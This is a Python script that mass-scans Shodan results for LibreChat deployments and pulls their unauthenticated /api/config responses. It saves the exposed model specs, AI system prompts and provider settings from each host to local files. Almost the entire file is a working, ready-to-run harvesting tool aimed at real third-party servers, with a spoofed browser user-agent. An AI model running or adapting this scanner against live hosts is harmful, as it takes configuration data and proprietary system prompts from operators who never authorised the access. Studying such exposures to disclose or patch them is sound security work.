#!/usr/bin/env python3
#
# librechat.py
# Search SHODAN for LibreChat chat front-ends. The /api/config endpoint
# answers without authentication and exposes modelSpecs including their
# system prompts (danny-avila/LibreChat issue #12688), plus the
# configured providers.
#
# Author: random_robbie

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from common import get_api_key, http_url, open_output

# Optionally hardcode your Shodan API key here, or leave empty to use $SHODAN_API_KEY
API_KEY = ""

import shodan
import requests

# Configuration
SEARCH_FOR = 'http.title:"LibreChat"'
CONFIG_PATH = "/api/config"
CFG_DIR = "cfg"
session = requests.Session()


def check_config(ip, port):
    """Check whether the LibreChat config API answers unauthenticated."""
    print("[*] Testing: " + ip + " on Port: " + port + "[*]\n")
    try:
        url = http_url(ip, port) + CONFIG_PATH
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
            "Connection": "close",
            "Accept": "application/json",
        }
        response = session.get(url, headers=headers, timeout=15, verify=False)
        if response.status_code == 200 and any(k in response.text for k in ("modelSpecs", "socialLogins", "registration")):
            with open_output(os.path.join(CFG_DIR, ip + "-librechat.json"), "a") as fh:
                fh.write(response.text + "\n")
            if '"modelSpecs"' in response.text:
                print("[*] LibreChat config + modelSpecs exposed Whooops.. [*]\n")
            else:
                print("[*] LibreChat config exposed Whooops.. [*]\n")
        else:
            print("[*] LibreChat config requires authentication. [*]\n")
    except KeyboardInterrupt:
        sys.exit("Ctrl-c pressed ...")
    except Exception as e:
        print(e)
        print("[*] Nothing Found on IP:" + ip + " [*]\n")


def main():
    api = shodan.Shodan(get_api_key(API_KEY))
    result = api.search(SEARCH_FOR)
    for service in result["matches"]:
        check_config(service["ip_str"], str(service["port"]))


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit("Ctrl-c pressed ...")
    except Exception as e:
        sys.exit("Error: %s" % e)
